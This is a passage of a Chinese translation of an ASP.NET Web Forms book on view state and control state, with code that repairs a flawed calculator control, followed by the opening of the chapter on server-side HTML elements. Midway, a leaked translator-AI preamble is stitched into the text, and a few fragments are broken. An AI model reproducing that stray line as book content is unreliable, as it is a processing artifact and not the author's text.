| `enableViewState` | 指定视图状态默认是否启用。值为 `true` 或 `false`，此设置可由单个 Web 窗体和控件覆盖。 |
| `viewStateEncryptionMode` | 指定视图状态的加密方式。此属性的值为 `Always`（始终加密视图状态）、`Never`（从不加密视图状态）和 `Auto`（仅在 Web 窗体或控件请求时加密视图状态）。默认值为 `Auto`。 |
| `enableViewStateMac` | 指定是否应对视图状态应用消息验证码。此代码是一种数字签名，可防止用户篡改视图状态数据。值为 `true`（默认值）和 `false`。 |

我们在列表中为所有三个属性选择了默认值——当然，这与省略这些属性的效果相同，但它让我们能够了解基线视图状态数据。

### 测量视图状态

单击按钮时，`SimpleState.aspx` Web 窗体生成的响应为 762 字节——这是一个较小的数据量，但对于如此简单的示例来说，这是我们所预期的。在这 762 字节中，有 236 字节是视图状态数据，占传输到客户端的总数据的 30% 以上。

![image](img/sq.jpg) **提示** 我们使用 Binary Fortress 提供的便捷 ASP.NET View State Helper 工具获取视图状态数据，该工具可从 `http://www.binaryfortress.com/ASPNET-ViewState-Helper` 获取。该工具是免费的，但如果你觉得它有用，可以进行捐赠。我们喜欢 Binary Fortress——他们制作了我们开发桌面上使用的多显示器任务栏工具，如果你有多个显示器，我们推荐使用。

你可以看到为什么视图状态名声如此之差。30% 的开销是显著的，大多数 Web 应用程序都会受益于避免这种开销。



它增加了为应用程序提供带宽的成本，并降低了用户的体验，尤其是在带宽有限的情况下。（不要太在意这个数字——我们正在处理一个非常简单的示例，并且没有太多实际标记来抵消视图状态数据的大小。）视图状态可能非常有用，但需要谨慎且节制地应用，并认清其本质：它是一种状态机制，将应用程序中的状态数据存储位置转移，使得用户浏览器而非服务器用于存储数据。这完全是合理的行为；只要您理解使用视图状态的影响，并且不要忘记，较小的服务器正在被较大的网络电缆所取代。

![image](img/sq.jpg) **注意** 我们并非建议您对视图状态数据的每一个字节都斤斤计较——尤其是因为如果您想使用视图状态和控件状态等功能，就不可能从 ASP.NET 请求中完全移除它。我们建议您花时间衡量应用程序生成的视图状态量，并判断其对您的项目是否合理。没有固定的视图状态数据量是可接受或不可接受的——只有当视图状态量逐渐增加，且没有人负责确保其被合理使用时，问题才会出现。

我们的建议是使用`Web.config`文件默认禁用整个应用程序的视图状态，仅对包含处理数据成本高昂的控件的 Web 窗体重新启用它（请记住——一个编写良好的控件不依赖视图状态来实现其核心功能，而是依赖控件状态）。在清单 32-16 中，您可以看到我们如何修改了`Web.config`文件。

***清单 32-16***。在 Web.config 文件中禁用视图状态

```
<?xml version="1.0"?>
<configuration>
    <system.web>
      <compilation debug="true" targetFramework="4.5" />
      <httpRuntime targetFramework="4.5" />
      <pages enableViewState="false">
        <controls>
          <add tagPrefix="CC" tagName="Counter" src="∼/Custom/Counter.ascx"/>
          <add tagPrefix="CC" assembly="ControlState" namespace="ControlState.Custom"/>
        </controls>
      </pages>
    </system.web>
</configuration>
```

我们通常省略其他属性，并使用加密和数据签名的默认值。

![image](img/sq.jpg) **提示** ASP.NET 视图状态助手工具能够解码请求中包含的视图状态，但前提是 MAC 代码被禁用且数据未加密。检查请求中存储了哪些数据可能很有用——但请记住，视图状态和控件状态数据是通过一个隐藏的`input`元素存储的。

请求中包含的视图状态数据量降至 152 字节——这仍然存在，因为用于存储数据的隐藏`input`元素中有一些基本结构，并且我们使用了控件状态数据，它不受`enableViewState`属性的影响。当然，它仍然占请求总大小的 22%，但这就是我们处理如此小示例时的情况。您可以通过启动应用程序、请求`SimpleState.aspx` Web 窗体并单击按钮来查看禁用视图状态的效果。结果如图 32-3 所示。

![9781430242543_Fig32-03.jpg](img/9781430242543_Fig32-03.jpg)

图 32-3。为整个应用程序禁用视图状态的效果

`SimpleTime`控件将为每个请求生成一个新的时间戳，第一个代码块的输出确认视图状态已被禁用。请注意，控件状态仍然启用，并且不受视图状态配置的影响。

### 配置 Web 窗体和控件视图状态

我们可以通过在`Page`指令上设置属性，在单个 Web 窗体中覆盖`Web.config`文件中的视图状态设置。在清单 32-17 中，您可以看到我们如何应用了三个属性，这些属性对应于上一节中我们在`Web.config`文件中使用的属性。

***清单 32-17***。在 SimpleState.aspx Web 窗体中配置视图状态

```
<%@ Page Language="C#" AutoEventWireup="true"
    EnableViewState="true" ViewStateEncryptionMode="Auto" EnableViewStateMac="true"
        ViewStateMode="Enabled"
    CodeBehind="SimpleState.aspx.cs" Inherits="ControlState.SimpleState" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style> div { margin-bottom: 10px;} </style>
</head>
<body>
    <form id="form1" runat="server">
        <div><cc:SimpleTime runat="server" /></div>

        <div>View state works: <%= ViewStateWorks %></div>
        <div>Control state works: <%= ControlStateWorks %></div>
        <button type="submit">Submit</button>
    </form>
</body>
</html>
```

清单中显示的三个属性对应于`Web.config`文件中使用的三个属性——它们具有相同的功能和允许值范围。还有第四个属性`ViewStateMode`，它是在 ASP.NET 4 中添加的，允许我们在配置单个页面和控件的视图状态时拥有更大的灵活性。此属性允许三个值：`Enabled`、`Disabled`和`Inherit`。前两个值不言自明，对于 Web 窗体，`Inherit`值（默认值）等同于`Enabled`——但对于控件并非如此，我们稍后会解释。要使 Web 窗体在其代码隐藏类中使用视图状态，必须满足两个条件：

1.  `EnableViewState`属性必须设置为`true`。
2.  `ViewStateMode`属性必须设置为`Enabled`或`Inherit`。

如果这两个条件中的任何一个不满足，则视图状态将无法用于 Web 窗体代码隐藏类，并且默认情况下也无法用于 Web 窗体包含的控件。我们稍后会回到控件，但您可以在清单 32-17 的指令中看到这些属性的效果，如图 32-4 所示。`Page`指令中指定的属性值会覆盖`Web.config`文件中的设置，并且由于两个条件都满足，我们在代码隐藏代码中对视图状态功能的使用是有效的。

![9781430242543_Fig32-04.jpg](img/9781430242543_Fig32-04.jpg)

图 32-4。Web 窗体中的视图状态由两个属性组合配置

### 配置控件视图状态

`ViewStateMode`属性的`Inherit`值会应用来自父组件的设置。Web 窗体没有父组件，这就是为什么`Enabled`和`Inherit`值等效的原因。然而，控件*确实*有父组件——要么是 Web 窗体，要么是包含它的控件。这意味着控件只有在满足*三个*条件时才能使用视图状态：

1.  Web 窗体（或`Web.config`文件）的`EnableViewState`属性或特性为`true`。
2.  控件的`EnableViewState`属性或特性为`true`。
3.  控件的`ViewStateMode`属性设置为`Enabled`（或继承`Enabled`设置）。

我们可以利用这三个条件，通过以下部分描述的两种方式来配置 Web 窗体中控件的视图状态。

![image](img/sq.jpg) **注意** 服务器控件的`EnableViewState`设置默认为`true`，这就是为什么我们在以下示例中没有显式设置此属性的值。用户控件的`EnableViewState`设置是通过`Web.config`文件中的`pages`元素设置的。



`config` 文件（适用于 Web 窗体与用户控件），并可通过在 `Control` 指令中应用 `EnableViewState` 进行覆盖。

### 选择性禁用视图状态

第一种方法是默认启用视图状态，然后对个别控件禁用它，如清单 32-18 所示，该清单展示了我们对 `SimpleState.aspx` 文件所做的更改。

**清单 32-18**. 在 `SimpleState.aspx` 文件中选择性禁用控件的视图状态

```
<%@ Page Language="C#" AutoEventWireup="true" 
    EnableViewState="true" ViewStateEncryptionMode="Auto" EnableViewStateMac="true" 
    ViewStateMode="Enabled" 
    CodeBehind="SimpleState.aspx.cs" Inherits="ControlState.SimpleState" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style> div { margin-bottom: 10px;} </style>
</head>
<body>
    <form id="form1" runat="server">
        <div><cc:SimpleTime runat="server"ViewStateMode="Disabled"/></div>
        <div>View state works: <%= ViewStateWorks %></div>
        <div>Control state works: <%= ControlStateWorks %></div>
        <button type="submit">Submit</button>
    </form>
</body>
</html>
```

我们在应用 `SimpleTime` 控件的元素上将 `ViewStateMode` 设置为 `Disabled`。这会禁用该控件及其包含的任何控件的视图状态（因为控件的默认设置为 `Inherit`，它们的行为将如同直接配置了 `Disabled` 值一样）。你可以在图 32-5 中看到效果——请注意，`SimpleTime` 控件报告它正在生成新的时间戳，而代码块则报告视图状态在 Web 窗体代码隐藏类中正常工作。

![9781430242543_Fig32-05.jpg](img/9781430242543_Fig32-05.jpg)

图 32-5. 对控件选择性禁用视图状态的效果

### 选择性启用视图状态

另一种方法是在 Web 窗体上禁用视图状态，然后对个别控件启用它。你可以在清单 32-19 中看到这种技术，该清单展示了我们对 `SimpleState.aspx` Web 窗体所做的更改。

**清单 32-19**. 在 `SimpleState.aspx` 文件中选择性启用控件的视图状态

```
<%@ Page Language="C#" AutoEventWireup="true" 
    EnableViewState="true" ViewStateEncryptionMode="Auto" EnableViewStateMac="true" 
    ViewStateMode="Disabled" 
    CodeBehind="SimpleState.aspx.cs" Inherits="ControlState.SimpleState" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style> div { margin-bottom: 10px;} </style>
</head>
<body>
    <form id="form1" runat="server">
        <div><cc:SimpleTime runat="server"ViewStateMode="Enabled"/></div>
        <div>View state works: <%= ViewStateWorks %></div>
        <div>Control state works: <%= ControlStateWorks %></div>
        <button type="submit">Submit</button>
    </form>
</body>
</html>
```

我们交换了 `Page` 指令和控件元素上 `ViewStateMode` 属性的值。这意味着 Web 窗体及其包含的控件（除了 `SimpleTime` 控件，我们已为其显式启用了视图状态）的视图状态被禁用。你可以在图 32-6 中看到效果，该图显示 `SimpleTime` 控件正在使用从视图状态检索的时间戳，而代码块则报告 Web 窗体代码隐藏类的视图状态已被禁用。（但再次注意，控件状态不受影响。）

![9781430242543_Fig32-06.jpg](img/9781430242543_Fig32-06.jpg)

图 32-6. 对控件选择性启用视图状态的效果

![image](img/sq.jpg)

**提示** 这是我们在大多数项目中使用的技术，因为它迫使我们显式地将视图状态数据添加到发送给客户端的响应中——我们建议你采用相同的方法。

### 综合运用

视图状态是一个容易被滥用的功能——这种情况经常发生，以至于大多数有经验的 Web 窗体开发者会采取防御姿态，默认禁用视图状态，只允许在最重要且可信的控件上使用它。我们将通过展示一些有助于创建行为良好的控件并避免常见陷阱的技术来结束本章。为此，我们将展示一种我们在接手项目时经常看到的编写糟糕的控件，并指出问题所在。在清单 32-20 中，你可以看到 `Custom/Calc.ascx` 文件的内容，其中包含我们问题控件的标记和代码块。

**清单 32-20**. `Custom/Calc.ascx` 文件的内容

```
<%@ Control Language="C#" AutoEventWireup="true" 
    EnableViewState="true" ViewStateMode="Enabled" 
    CodeBehind="Calc.ascx.cs" Inherits="ControlState.Custom.Calc" %>

<div>
    <input id="firstValue" runat="server" value="10"/> +
    <input id="secondValue" runat="server" value ="31"/>
    <asp:Button Text=" = " OnClick="HandleButtonClick" runat="server" />
    <span id="resultValue" runat="server" />
</div>

<div>
    <h3>History:</h3>
    <ul>
    <asp:Repeater ItemType="System.String" 
            SelectMethod="GetHistory" runat="server">
        <ItemTemplate>
            <li><%# Item %></li>
        </ItemTemplate>
    </asp:Repeater>
    </ul>
</div>
```

我们新的 Web 窗体将为用户提供另一个简单的计算器（计算器与时间戳一样，是 ASP.NET 示例的中流砥柱），该计算器将两个数字相加，并显示最近执行的计算历史记录。

我们使用了一对服务器端 `input` 元素来收集用户要相加的值，并使用一个 `Repeater` 来显示计算历史。我们使用了一个富 UI `Button` 控件来提交表单——这是一种我们经常看到的组合，因为许多开发者最初都被事件处理方法在代码隐藏类中保持代码分离的方式所吸引，如清单 32-21 所示。

**清单 32-21**. `Custom.Calc.ascx.cs` 文件的内容

```
using System;
using System.Collections.Generic;
using System.Linq;

namespace ControlState.Custom {
    [Serializable]
    public class CalcState {
        public string FirstValue { get; set; }
        public string SecondValue { get; set; }
        public List<string> History { get; set; }
    }

    public partial class Calc : System.Web.UI.UserControl {
        private List<string> history = new List<string>();

        protected void Page_Load(object sender, EventArgs args) {
            CalcState state = ViewState["state"] as CalcState;
            if (state != null) {
                firstValue.Value = state.FirstValue;
                secondValue.Value = state.SecondValue;
                history = state.History;
            } else {
                firstValue.Value = "10";
                secondValue.Value = "31";
            }
        }

        protected void HandleButtonClick(object sender, EventArgs args) {
            int result = int.Parse(firstValue.Value) + int.Parse(secondValue.Value);
            resultValue.InnerText = result.ToString();
            history.Insert(0, string.Format("{0} + {1} = {2}",
                firstValue.Value, secondValue.Value, result));
            ViewState["state"] = new CalcState { FirstValue = firstValue.Value,
                SecondValue = secondValue.
```



```csharp
Value, History = history };
        }
        public IEnumerable<string> GetHistory() {
            return history.Take(3);
        }
    }
}
```

![image](img/sq.jpg) **注意** 您可能会认为我们为了强调问题而创建了一个不切实际的示例，但我们在此描述的每个问题都是我们在真实项目中经常遇到的——尽管它们并不总是同时出现在同一段代码中。通过向您展示我们最常见的问题及其修复方法，我们希望帮助您避免这些常见陷阱。

我们定义了一个 `CalcState` 类，将使用视图状态进行存储。代码隐藏类通过恢复视图状态数据来处理 `Load` 事件，在 `HandleButtonClick` 方法中响应 `Button` 控件的点击，并通过 `GetHistory` 方法为 `Repeater` 控件提供所需数据。我们需要一个 Web 窗体来添加 `Calc` 控件，在清单 32-22 中可以看到 `HistoryCalc.aspx` 文件的内容。

***清单 32-22***。`HistoryCalc.aspx` 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    EnableViewState="true" ViewStateMode="Enabled"
    CodeBehind="HistoryCalc.aspx.cs" Inherits="ControlState.HistoryCalc" %>

<%@ Register TagPrefix="CC" TagName="Calc" Src="∼/Custom/Calc.ascx" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
</head>
<body>
    <form id="form1" runat="server">
        <CC:Calc runat="server" />
    </form>
</body>
</html>
```

![image](img/sq.jpg) **提示** 我们使用 `Register` 指令注册了控件，并将其应用于 `form` 元素内。`HistoryCalc.aspx` Web 窗体仅用于承载我们的控件，因此无需对 `HistoryCalc.aspx.cs` 代码隐藏文件进行任何更改。

您可以通过启动应用程序并请求 `HistoryCalc.aspx` Web 窗体来测试该控件。要执行计算，请在 `input` 元素中输入值并点击按钮。除非您在不更改 `input` 元素值的情况下点击按钮，否则不会得到预期的结果——该控件存在严重缺陷，总是产生相同的结果，并且不显示任何历史记录，如图 32-7 所示。

![9781430242543_Fig32-07.jpg](img/9781430242543_Fig32-07.jpg)

图 32-7。有缺陷的 `Calc` 控件

在接下来的章节中，我们将解释导致控件无法正常工作的不同问题以及如何修复每个问题。

### 对输入元素使用视图状态

我们在视图状态中遇到的最常见问题是，控件试图使 `input` 元素具有状态性，以便用户输入的值会显示在发送回浏览器的响应中。这是一个好主意——尤其是在验证用户提交的数据并可能需要用户进行更正时。让用户重新输入大量数据来纠正一个简单的拼写错误或遗漏字段是非常令人沮丧的，大多数人都遇到过这种 Web 表单。

这听起来很自然——您需要一个*有状态的*输入元素，这暗示了视图*状态*是解决方案。听起来没错——但它不起作用，并且会导致要么丢弃用户提供的数据而使用状态数据，要么丢弃状态数据而使用用户输入。我们的示例控件陷入了第一个陷阱，丢弃了用户数据，这就是为什么无论用户输入什么值，点击按钮的效果都是计算 `10` 和 `31` 的和。

这个问题因使用丰富的 UI `Button` 控件而变得更加复杂，该控件在 `Load` 事件的处理程序根据状态数据设置了这些值之后，才从服务器端 `input` 元素获取值。

丰富的 UI 控件事件在 `Load` 事件之后才会触发，我们不热衷于丰富 UI 控件的一个原因是，分离事件往往会隐藏代码执行的顺序。如果我们用常规的 `button` 元素替换 `Button` 控件，可以使有状态的 `input` 元素问题更加明显，如清单 32-23 所示。

***清单 32-23***。在 `Custom/Calc.ascx` 文件中将 `Button` 控件替换为 `button` 元素

```
<%@ Control Language="C#" AutoEventWireup="true"
    EnableViewState="true" ViewStateMode="Enabled"
    CodeBehind="Calc.ascx.cs" Inherits="ControlState.Custom.Calc" %>

<div>
    <input id="firstValue" runat="server" value="10"/> +
    <input id="secondValue" runat="server" value ="31"/>
    <button type="submit"> = </button>
    <span id="resultValue" runat="server" />
</div>

<div>
    <h3>历史记录：</h3>
    <ul>
    <asp:Repeater ItemType="System.String"
            SelectMethod="GetHistory" runat="server">
        <ItemTemplate>
            <li><%# Item %></li>
        </ItemTemplate>
    </asp:Repeater>
    </ul>
</div>
```

然后，我们可以将 `Button` 事件处理程序中的代码合并到 `Load` 事件处理方法中，如清单 32-24 所示。

***清单 32-24***。在 `Custom/Calc.ascx.cs` 文件中将事件处理程序代码合并到单个方法中

```
using System;
using System.Collections.Generic;
using System.Linq;

namespace ControlState.Custom
{
    [Serializable]
    public class CalcState {
        public string FirstValue { get; set; }
        public string SecondValue { get; set; }
        public List<string> History { get; set; }
    }

    public partial class Calc : System.Web.UI.UserControl {
        private List<string> history = new List<string>();

        protected void Page_Load(object sender, EventArgs args) {
            CalcState state = ViewState["state"] as CalcState;
            if (state != null) {
                firstValue.Value = state.FirstValue;
                secondValue.Value = state.SecondValue;
                history = state.History;
            } else {
                firstValue.Value = "10";
                secondValue.Value = "31";
            }

            if (IsPostBack) {
                int result = int.Parse(firstValue.Value) + int.Parse(secondValue.Value);
                resultValue.InnerText = result.ToString();
                history.Insert(0, string.Format("{0} + {1} = {2}", firstValue.Value,
                    secondValue.Value, result));
                ViewState["state"] = new CalcState {
                    FirstValue = firstValue.Value,
                    SecondValue = secondValue.Value,
                    History = history
                };
            }
        }

        public IEnumerable<string> GetHistory() {
            return history.Take(3);
        }
    }
}
```

这使得问题更容易看清。当存在视图状态数据时，我们将 `input` 元素的值设置为 `CalcState` 对象中的值——当没有状态数据时，我们应用默认值 `10` 和 `31`。这发生在处理 `button` 点击之前，这意味着我们丢弃了用户提供的值。

### 解决问题

解决这个问题的方法是不使用视图状态数据来设置收集用户数据的元素的内容——在本例中是 `input` 元素，但更一般地，任何表单可以包含的元素，包括 `select` 和 `textarea` 元素。要创建有状态的效果，我们只需要记住在执行计算后设置 `input` 元素的值——这是我们在本章前面“通过表单元素添加状态”部分中演示的技术。



在我们的示例中，解决方案甚至更简单，因为服务器端的 `input` 元素会自动处理这个问题——我们只需从代码隐藏文件中删除有问题的代码，计算就能正常工作了，如清单 32-25 所示。

**清单 32-25** 修复 `Custom/Calc.ascx.cs` 文件中的有状态输入元素问题

```
using System;
using System.Collections.Generic;
using System.Linq;

namespace ControlState.Custom
{
    [Serializable]
    public class CalcState {
        public List<string> History { get; set; }
    }

    public partial class Calc : System.Web.UI.UserControl {
        private List<string> history = new List<string>();

        protected void Page_Load(object sender, EventArgs args) {

            CalcState state = ViewState["state"] as CalcState;
            if (state != null) {
                history = state.History;
            }

            if (IsPostBack) {
                int result = int.Parse(firstValue.Value) + int.Parse(secondValue.Value);
                resultValue.InnerText = result.ToString();
                history.Insert(0, string.Format("{0} + {1} = {2}", firstValue.Value,
                    secondValue.Value, result));
                ViewState["state"] = new CalcState {
                    History = history
                };
            }
        }

        public IEnumerable<string> GetHistory() {
            return history.Take(3);
        }
    }
}
```

现在启动应用程序并请求 `HistoryCalc.aspx` Web 窗体，你会发现 `input` 元素会保留你输入的值，并且计算也能正确执行。

### 在子控件中使用视图状态

我们的 `Calc` 控件没有显示任何计算历史记录，尽管我们生成了历史数据并将其存储为视图状态。这是因为我们用来显示历史记录的 `Repeater` 控件维护着它*自己*的视图状态数据，这些数据是在首次请求 Web 窗体时创建的——此时还没有任何历史记录需要存储，这就是为什么没有历史数据显示给用户。

正如我们将在第 36 章和第 37 章中解释的那样，数据控件（`Repeater` 是其中之一）假设它们显示的数据获取成本太高，不适合每次请求都重新获取——对于某些应用程序来说，这可能是真的，例如，数据可能是复杂数据库查询的结果。数据控件使用视图状态存储从 `SelectMethod` 属性指定的方法获取的数据，并且在收到明确指示之前不会更新这些数据。

我们将在第 36 章和第 37 章中详细介绍数据控件的工作原理，但更新数据的最简单方法是调用 `DataBind` 方法，该方法会导致 Web 窗体中的所有控件刷新其数据。你可以在清单 32-26 中看到我们如何在 `Calc.asax.cs` 文件的 `Load` 事件处理程序中应用此方法。

**清单 32-26** 刷新 `Calc.ascx.cs` 文件中 Repeater 控件显示的数据

```
...
protected void Page_Load(object sender, EventArgs args) {

    CalcState state = ViewState["state"] as CalcState;
    if (state != null) {
        history = state.History;
    }

    if (IsPostBack) {
        int result = int.Parse(firstValue.Value) + int.Parse(secondValue.Value);
        resultValue.InnerText = result.ToString();
        history.Insert(0, string.Format("{0} + {1} = {2}", firstValue.Value,
            secondValue.Value, result));
        ViewState["state"] = new CalcState {
            History = history
        };
        DataBind();
    }
}
...
```

我们本可以直接在 `Repeater` 控件对象上调用 `DataBind` 方法，但我们选择在 Web 窗体代码隐藏类上调用该方法。

效果是一样的，因为 Web 窗体中只有一个数据控件，但在代码隐藏类上调用该方法的效果是定位并更新 Web 窗体中包含的所有控件所显示的所有缓存数据。结果是 `Repeater` 控件会为每次请求更新其视图状态数据，从而显示计算历史记录，如图 32-8 所示。

![9781430242543_Fig32-08.jpg](img/9781430242543_Fig32-08.jpg)

图 32-8. 使用 `DataBind` 方法更新 `Repeater` 数据

### 防止视图状态重复

使用 `DataBind` 方法可以确保显示计算历史记录，但这又产生了另一个问题。历史数据在视图状态中被存储了两次——一次由我们的代码隐藏类存储，另一次由 `Repeater` 控件存储。我们*真正*需要做的是禁用 `Repeater` 的视图状态，这样我们的代码隐藏类就成为历史状态数据的唯一来源。我们可以在 `Custom/Calc.ascx` 文件中应用 `Repeater` 控件时，将 `ViewStateMode` 属性设置为 `Disabled` 来禁用视图状态，如清单 32-27 所示。

**清单 32-27** 在 `Custom/Calc.ascx` 文件中禁用 Repeater 控件的视图状态

```
<%@ Control Language="C#" AutoEventWireup="true"
    EnableViewState="true" ViewStateMode="Enabled"
    CodeBehind="Calc.ascx.cs" Inherits="ControlState.Custom.Calc" %>

<div>
    <input id="firstValue" runat="server" value="10"/> +
    <input id="secondValue" runat="server" value ="31"/>
    <button type="submit"> = </button>
    <span id="resultValue" runat="server" />
</div>

<div>
    <h3>历史记录:</h3>
    <ul>
    <asp:Repeater ItemType="System.String"
            SelectMethod="GetHistory" runat="server" ViewStateMode="Disabled">
        <ItemTemplate>
            <li><%# Item %></li>
        </ItemTemplate>
    </asp:Repeater>
    </ul>
</div>
```

回想一下，控件只有在满足三个条件时才能使用视图状态——因此，通过设置 `ViewStateMode` 属性，我们确保其中一个条件无法满足，从而禁用了 `Repeater` 控件的视图状态。（我们稍后会移除对 `DataBind` 方法的调用——但暂时保留它也无妨）。对于我们的示例控件来说，差异很小，因为我们的历史记录包含的数据量很小，但对于实际项目来说，重复的视图状态数据可能会显著增加浏览器和服务器之间传输的视图状态数据量。

### 向视图状态添加数据

下一个问题在常规开发和测试期间并不总是出现，因为它需要时间才会成为一个问题。我们构建计算历史记录的方式与显示它的方式之间存在不匹配。以下是向历史记录添加数据的语句：

```
...
if (IsPostBack) {
    int result = int.Parse(firstValue.Value) + int.Parse(secondValue.Value);
    resultValue.InnerText = result.ToString();
    history.Insert(0, string.Format("{0} + {1} = {2}", firstValue.Value,
        secondValue.Value, result));
    ViewState["state"] = new CalcState {
        History = history
    };
    DataBind();
}
...
```

以下是向 `Repeater` 控件提供要显示的历史记录的方法：

```
...
public IEnumerable<string> GetHistory() {
    return history.Take(3);
}
...
```

`Take` 方法是一个方便的 LINQ 扩展方法（如第 3 章所述），它返回序列中的前几个元素——在本例中，我们显示三个项目。问题是，每次用户执行计算时，我们都会不断添加历史数据，然后在向用户显示历史记录时丢弃除前三个项目之外的所有数据。随着时间的推移，视图状态数据会不断增长，但我们仍然只会保留三个项目而丢弃其余所有数据。


好的，作为一名高级文档工程师和翻译员，我将严格遵循您提供的注意事项和示例，将给定的英文文本翻译成中文。


此问题通常由视图状态数据的处理方式发生变化（例如，我们可能一开始向用户显示完整的计算历史，但后来决定只显示最近的三项）或因为数据被存储*以防万一*我们以后可能需要它而引起。重要的是，只使用视图状态存储尽可能少的数据，这意味着不要为了“以防万一”而存储数据，并且要密切关注视图数据的创建和使用方式的变化所产生的影响。在清单 32-28 中，您可以看到我们如何更新 `Custom/Calc.ascx.cs` 文件来修复此问题（并且我们已从前面的部分中删除了对 `DataBind` 的冗余调用）。

**清单 32-28**。限制 `Custom/Calc.ascx.cs` 文件中的视图状态数据量

```
using System;
using System.Collections.Generic;

namespace ControlState.Custom {
    [Serializable]
    public class CalcState {
        public List<string> History { get; set; }
    }

    public partial class Calc : System.Web.UI.UserControl {
        private List<string> history = new List<string>();

        protected void Page_Load(object sender, EventArgs args) {

            CalcState state = ViewState["state"] as CalcState;
            if (state != null) {
                history = state.History;
            }

            if (IsPostBack) {
                int result = int.Parse(firstValue.Value) + int.Parse(secondValue.Value);
                resultValue.InnerText = result.ToString();
                history.Insert(0, string.Format("{0} + {1} = {2}", firstValue.Value,
                    secondValue.Value, result));
                ViewState["state"] = new CalcState {
                    History = history.Count > 3 ? history.GetRange(0, 3) : history
                };
            }
        }

        public IEnumerable<string> GetHistory() {
            return history;
        }
    }
}
```

通过此更改，我们限制了添加到请求中的数据量。

### 混淆视图状态和控件状态

最后一个要解决的问题是，当我们真正需要的是控件状态时，却使用了视图状态。请记住，视图状态可以在应用控件时被禁用，并且只应用于在请求处理期间可以重新创建的数据。无法重新创建的数据需要存储在某处——这意味着，如果您想将数据存储在发送给浏览器的响应中，就需要使用控件状态。我们可以通过在 `HistoryCalc.aspx` Web 窗体中禁用 `Calc` 控件的视图状态来演示此问题，如清单 32-29 所示。

**清单 32-29**。在 `HistoryCalc.aspx` 文件中禁用 `Calc` 控件的视图状态

```
<%@ Page Language="C#" AutoEventWireup="true"
    EnableViewState="true" ViewStateMode="Enabled"
    CodeBehind="HistoryCalc.aspx.cs" Inherits="ControlState.HistoryCalc" %>

<%@ Register TagPrefix="CC" TagName="Calc" Src="∼/Custom/Calc.ascx" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
</head>
<body>
    <form id="form1" runat="server">
        <CC:Calc runat="server" ViewStateMode="Disabled" />
    </form>
</body>
</html>
```

禁用视图状态意味着历史记录中只显示最近的一次计算。要解决此问题，我们必须切换到控件状态，如清单 32-30 所示。

**清单 32-30**。在 `Custom/Calc.ascx.cs` 文件中使用控件状态

```
using System;
using System.Collections.Generic;

namespace ControlState.Custom {
    public partial class Calc : System.Web.UI.UserControl {
        private List<string> history = new List<string>();

        protected void Page_Init(object sender, EventArgs args) {
            Page.RegisterRequiresControlState(this);
        }

        protected override void LoadControlState(object savedState) {
            history = savedState as List<string> ?? new List<string>();
        }

        protected override object SaveControlState() {
            return history.Count > 3 ? history.GetRange(0, 3) : history;
        }

        protected void Page_Load(object sender, EventArgs args) {
            if (IsPostBack) {
                int result = int.Parse(firstValue.Value) + int.Parse(secondValue.Value);
                resultValue.InnerText = result.ToString();
                history.Insert(0, string.Format("{0} + {1} = {2}", firstValue.Value,
                    secondValue.Value, result));
            }
        }

        public IEnumerable<string> GetHistory() {
            return history;
        }
    }
}
```

我们借此机会移除了 `CalcState` 类，它已成为单个属性的包装器——相反，我们直接存储历史数据项的集合。复杂对象的序列化会增加添加到请求中的数据开销，应尽可能避免。

我们更改的结果是一个运行正常、正确存储其状态数据，并且不会逐渐增加浏览器和应用程序之间传输数据量的控件。更主观地说，我们认为最终的代码更易于阅读、更易于理解，并且从长远来看更易于维护。

### 总结

在本章中，我们解释了管理控件状态的不同方法。我们的主要焦点是视图状态功能和相关的控件状态，如果谨慎应用，这些功能会很有用，但如果不小心，很容易给应用程序增加大量开销。在本章的最后，我们向您展示了我们最常遇到的控件状态错误，并解释了如何解决每个错误。在第 33 章中，我们将向您展示 ASP.NET 如何处理服务器端 HTML 元素。

# 第 33 章

![image](img/frontdot.jpg)

## 服务器端 HTML 元素

ASP.NET 通过使用控件来表示服务器端 HTML 元素，从而支持它们。在本章中，我们将解释元素和控件之间的关系，向您展示如何应用它们，并演示它们的用法。

![image](img/sq.jpg) **注意** 本章是关于 ASP.NET 服务器端元素及其表示的控件类。我们不解释 HTML 元素本身的作用或目的，因为这本身就是一个主题。Adam 在他的书 *The Definitive Guide to HTML5* (Apress, 2011) 中详细介绍了每个 HTML 元素。

### 准备示例项目

对于本章，我们使用 Visual Studio `ASP.NET 空 Web 应用程序` 项目模板创建了一个名为 `ServerSideHtml` 的新项目。在本章中，我们将创建 Web 窗体来演示不同的控件类，因此我们现在不需要创建任何示例。

### 理解服务器端元素

服务器端 HTML 元素是 Web 窗体或用户控件中的一个常规 HTML 元素，对其应用了 `runat` 属性并将其设置为 `server`。服务器端 HTML 元素允许我们从 Web 窗体和控件的代码隐藏类中操作 HTML 内容。在接下来的章节中，我们将简要概述这种编程式访问有用的原因，并将服务器端 HTML 元素的行为与其标准 HTML 对应元素进行对比。在我们深入探讨细节之前，值得记住的是，每个服务器端 HTML 元素都由 `System.Web.UI.HtmlControls` 命名空间中的一个控件表示——这些控件会自动添加到从 Web 窗体或用户控件生成的动态类中，正如我们在第 12 章中所述。

![image](images/sq.



### 服务器端 HTML 元素与控件映射

**注意**：服务器端 HTML 元素与表示它们的控件之间的映射关系无法由应用程序开发人员更改（这项工作在 ASP.NET Framework 内部的一个类中完成）。这意味着创建自定义 HTML 控件几乎没有意义，因为它们永远不会被用来表示声明性元素。如果你想处理没有对应控件类的元素，请使用 `HtmlGenericControl` 类，我们将在本章末尾介绍该类。

### 使用基类功能

在开始研究不同类型的服务器端控件类之前，我们将先检查为所有服务器端 HTML 元素提供通用行为的基类。如前所述，服务器端 HTML 元素由 `System.Web.UI.HtmlControls` 命名空间中的控件类表示。所有服务器端 HTML 控件都派生自 `HtmlControl` 类，而该类又派生自 `System.Web.UI.Control`——这意味着服务器端 HTML 元素类可以访问我们在 Web Forms、用户控件和服务器控件中使用的相同上下文对象，如第 29 章所述。`HtmlControls` 类定义了表 33-1 中描述的附加属性和方法。

表 33-1。`HtmlControl` 类定义的属性和方法

| 名称 | 描述 |
